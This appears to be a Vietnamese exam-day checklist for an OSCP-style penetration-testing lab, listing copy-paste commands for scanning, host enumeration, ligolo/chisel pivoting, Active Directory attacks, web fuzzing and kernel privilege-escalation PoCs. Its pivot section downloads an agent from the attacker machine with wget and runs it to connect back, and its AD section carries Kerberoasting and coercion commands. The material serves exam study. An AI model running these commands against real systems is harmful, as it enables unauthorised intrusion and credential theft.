# 09. CHECKLIST NGÀY THI & ONE-LINER

> **Ưu tiên mở `00_MASTER_STEP_BY_STEP.md` trước.** File này là checklist nhanh; master là lộ trình tuần tự đầy đủ.

## 0. Trước khi vào phòng thi (5 phút)

```bash
# 0. Nạp PATH (sshpass, sshuttle, adb, ligolo, chisel)
source /home/kali/OnThi_2026/env.sh

# 1. Kiểm tra mạng
ip a; ip route; cat /etc/resolv.conf

# 2. Kiểm tra tool/PoC
ls -lh /home/kali/OnThi_2026/tools/ligolo
ls -lh /home/kali/OnThi_2026/tools/chisel
ls -lh /home/kali/OnThi_2026/tools/windows
ls -lh /home/kali/OnThi_2026/tools/linux
ls -d /home/kali/OnThi_2026/PoC/* | head

# 3. Wordlist (đã giải nén sẵn)
ls -lh /home/kali/OnThi_2026/wordlists/
# hoặc: [ -f /usr/share/wordlists/rockyou.txt ] || sudo gunzip -k /usr/share/wordlists/rockyou.txt.gz

# 4. Tạo thư mục ghi chú
mkdir -p /home/kali/OnThi_2026/notes
```

Mở sẵn:
- `docs/09_CHECKLIST_NGAY-THI.md` (file này)
- `docs/01_RECON_TONG-HOP.md`
- `docs/02_PIVOT_2-LOP.md`
- `docs/03_LINUX_PRIVESC.md`
- `docs/04_WINDOWS_PRIVESC.md`
- `docs/05_AD_ATTACKS.md`
- `docs/06_WEB_CVE_2024-2026.md`

## 1. Quy trình 15 phút đầu

1. Xác định IP Kali, subnet, gateway.
2. `nmap -sn` toàn subnet -> danh sách host.
3. `nmap -p- --min-rate 3000 -T4` từng host DMZ.
4. Với host có web: `whatweb`, `curl -sI`, `gobuster/ffuf`.
5. Với host có SMB: `nxc smb`, `smbclient -L`, `enum4linux`.
6. Ghi chú ngay host nào có gì.

## 2. Checklist từng host

- [ ] Full TCP scan + UDP top ports.
- [ ] Version/OS; lưu `-oA`.
- [ ] Web: paths, source/JS, backup, robots, version, CVE.
- [ ] SMB/FTP/NFS/SNMP/Redis/DB/LDAP (nếu có).
- [ ] Default creds / credential reuse / brute force (timebox).
- [ ] Initial access -> shell.
- [ ] `whoami/id/hostname/ip a` + lưu output.
- [ ] Post-enum: sudo, SUID, cap, cron, service, config, history, network.
- [ ] Privesc -> root/SYSTEM.
- [ ] Flag user + flag root/SYSTEM, chụp ảnh.
- [ ] Tìm creds/subnet mới -> pivot.
- [ ] Cập nhật notes + báo cáo.

## 3. Block copy-paste: Linux enum

```bash
echo "=== ID ==="; id; whoami; hostname
echo "=== OS/KERNEL ==="; uname -a; cat /etc/os-release; cat /proc/version
echo "=== SUDO ==="; sudo -l 2>&1; sudo -V 2>&1 | head -3
echo "=== SUID ==="; find / -perm -4000 -type f 2>/dev/null
echo "=== CAP ==="; getcap -r / 2>/dev/null
echo "=== CRON ==="; cat /etc/crontab; ls -la /etc/cron.* /var/spool/cron/crontabs 2>/dev/null
echo "=== NET ==="; ip a; ip route; cat /etc/hosts; cat /etc/resolv.conf
echo "=== HOME/OPT ==="; ls -la /home /root /opt /tmp /var/backups 2>/dev/null
echo "=== FLAGS ==="; find / -maxdepth 4 \( -iname '*flag*' -o -iname 'local.txt' -o -iname 'proof.txt' -o -iname 'user.txt' -o -iname 'root.txt' \) 2>/dev/null
```

## 4. Block copy-paste: Windows enum

```cmd
whoami /all
hostname
systeminfo
wmic os get caption,version,buildnumber
ipconfig /all
route print
arp -a
netstat -ano
net user
net localgroup administrators
cmdkey /list
sc query type= service state= all
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"
dir C:\Users /s /b *local* *proof* *flag* *key* 2>nul
```

PowerShell:

```powershell
powershell -ep bypass -nop
Get-CimInstance Win32_Service | Select Name,State,StartMode,StartName,PathName
Get-ScheduledTask | Select TaskName,TaskPath,State,Author
Get-ChildItem -Path C:\Users,C:\ -Recurse -Include *local*,*proof*,*flag*,*key* -ErrorAction SilentlyContinue | Select FullName
Get-Content (Get-PSReadlineOption).HistorySavePath -ErrorAction SilentlyContinue
```

## 5. Block copy-paste: Pivot

```bash
# Ligolo
sudo ip tuntap add user kali mode tun ligolo 2>/dev/null || true
sudo ip link set ligolo up
/home/kali/OnThi_2026/tools/ligolo/ligolo-proxy -selfcert -laddr 0.0.0.0:11601

# Trên pivot (Linux)
wget http://<KALI>:8000/agent-linux -O /tmp/agent && chmod +x /tmp/agent
/tmp/agent -connect <KALI>:11601 -ignore-cert -retry &

# Trong ligolo
session
1
ifconfig
start

# Kali route
sudo ip route add <SUBNET>/24 dev ligolo
```

Listener:

```text
listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp
listener_add --addr 0.0.0.0:445 --to 127.0.0.1:445 --tcp
```

Proxychains (khi dùng Chisel/SSH):

```bash
proxychains4 -q nmap -sT -Pn -p- <IP>
proxychains4 -q nxc smb <IP> -u user -p pass
proxychains4 -q impacket-psexec domain/user:pass@<IP>
proxychains4 -q evil-winrm -i <IP> -u user -p pass
proxychains4 -q xfreerdp3 /v:<IP> /u:user /p:pass /cert:ignore
```

## 6. Block copy-paste: AD

```bash
nxc smb <DC> -u <USER> -p <PASS>
nxc ldap <DC> -u <USER> -p <PASS> --users --groups --computers --pass-pol --trusted-for-delegation --admin-count
nxc smb <DC> -u <USER> -p <PASS> --shares
bloodhound-python -u <USER> -p <PASS> -d <DOMAIN> -ns <DC> -c All
certipy-ad find -u <USER>@<DOMAIN> -p <PASS> -dc-ip <DC> -vulnerable -stdout
nxc ldap <DC> -u <USER> -p <PASS> -M adcs
nxc ldap <DC> -u <USER> -p <PASS> -M badsuccessor
nxc smb <DC> -u <USER> -p <PASS> -M ntlm_reflection
nxc smb <DC> -u <USER> -p <PASS> -M coerce_plus -o LISTENER=<KALI>
impacket-GetUserSPNs <DOMAIN>/<USER>:<PASS> -dc-ip <DC> -request
impacket-GetNPUsers <DOMAIN>/ -dc-ip <DC> -usersfile users.txt -format hashcat
```

## 7. Block copy-paste: Flag & evidence

```bash
# Linux
whoami; id; hostname; ip a
cat /home/<user>/local.txt 2>/dev/null
cat /root/proof.txt 2>/dev/null
```

```cmd
whoami /all
hostname
ipconfig /all
type C:\Users\<user>\Desktop\local.txt
type C:\Users\Administrator\Desktop\proof.txt
```

## 8. Block copy-paste: Web

```bash
whatweb -a 3 http://<IP>
curl -skI http://<IP>
curl -sk http://<IP>/robots.txt
curl -sk http://<IP>/.env
gobuster dir -u http://<IP> -w /usr/share/dirb/wordlists/common.txt -x php,html,txt,bak,zip,js,json,config -t 30
ffuf -u http://<IP>/FUZZ -w /usr/share/dirb/wordlists/big.txt -fc 404 -t 30
nikto -h http://<IP> -C all
searchsploit <product> <version>
nuclei -u http://<IP> -tags cve -severity critical,high
```

## 9. Block copy-paste: Linux kernel LPE

```bash
uname -a; cat /proc/version
# CopyFail (local)
python3 /home/kali/OnThi_2026/PoC/copy-fail-CVE-2026-31431/copy_fail_exp.py
# DirtyFrag
# cd /home/kali/OnThi_2026/PoC/dirtyfrag && gcc -O0 -Wall -o exp exp.c -lutil && ./exp
# Fragnesia
# gcc -O2 -w fragnesia.c -o exp && ./exp && /usr/bin/su
# CVE-2024-1086
# cd /home/kali/OnThi_2026/PoC/CVE-2024-1086 && make && ./exploit
# sudo chroot
# ./sudo-chwoot.sh
```

## 10. Block copy-paste: Windows privesc

```cmd
whoami /priv
sc query type= service state= all
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"
accesschk.exe -uwcqv "Everyone" *
accesschk.exe -uwcqv "Users" *
icacls "C:\Program Files"
cmdkey /list
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

## 11. Lỗi thường gặp (đừng mắc)

1. Chỉ scan top 1000 port -> sót port cao (8080, 8090, 5985, 2049, 6379...). Luôn `-p-`.
2. Quên UDP (SNMP, NFS, TFTP).
3. Quên kiểm tra source/JS/backup/config.
4. Quên thử default creds và credential reuse trước khi brute.
5. Brute quá lâu -> quá 5 phút không ra thì chuyển hướng.
6. Quên `sudo -l`, SUID, capabilities, cron.
7. Quên kiểm tra `uname -a` và kernel PoC mới.
8. Quên `whoami /priv` trên Windows.
9. Quên kiểm tra service path/ACL/DLL.
10. Quên đồng bộ giờ Kerberos.
11. Dùng `proxychains nmap -sS` -> lỗi; dùng `-sT`.
12. Quên listener cho reverse shell qua pivot.
13. Quên lưu output/screenshot -> mất bằng chứng báo cáo.
14. Quên kiểm tra `ip a`/`ipconfig` sau khi có shell mới -> không thấy subnet.
15. Quên thử credential tìm được trên tất cả dịch vụ (SSH, SMB, WinRM, RDP, web admin, DB).
16. Quên kiểm tra ADCS (`certipy-ad find`) và BadSuccessor/Certighost.
17. Quên kiểm tra `cmdkey /list`, PowerShell history, unattend.xml.
18. Quên `x86_64-w64-mingw32-gcc` khi build DLL/EXE.
19. Dùng PoC không đúng kiến trúc/phiên bản -> đọc README, kiểm tra version.
20. Reboot máy sau kernel page-cache exploit -> tránh.

## 12. Checklist báo cáo

- [ ] Thông tin chung: IP Kali, danh sách mục tiêu, vai trò.
- [ ] Tổng quan khai thác (methodology OSCP).
- [ ] Từng mục tiêu: recon (nmap), initial access, post-enum, privesc, flag.
- [ ] Hình ảnh: nmap, web, exploit, shell, privesc, flag.
- [ ] Flag: đủ 12 flag (2/máy), ghi rõ đường dẫn.
- [ ] Nguyên nhân + khắc phục (nếu mẫu yêu cầu).
- [ ] Tên file, định dạng theo yêu cầu đề.

## 13. Liên hệ nhanh

- PoC local: `/home/kali/OnThi_2026/PoC/`
- Tool: `/home/kali/OnThi_2026/tools/`
- Tài liệu: `/home/kali/OnThi_2026/docs/`
- Ghi chú: `/home/kali/OnThi_2026/notes/`
- Flag: `/home/kali/OnThi_2026/flags/flags.txt`
- **Playbook từng bước: `docs/12_PLAYBOOK_TUNG-BUOC.md`**
- **Dấu hiệu nhận diện CVE: `docs/13_DAU-HIEU_NHAN-DIEN-CVE.md`**
- **Tunnel SSH/Linux-AD: `docs/14_TUNNEL_SSH_VA_AD.md`**
- **Chisel & SSH -D: `docs/16_CHISEL_VA_SSH_DYNAMIC.md`**
- **Toàn bộ lệnh tool: `docs/15_TOOLS_REFERENCE.md`**
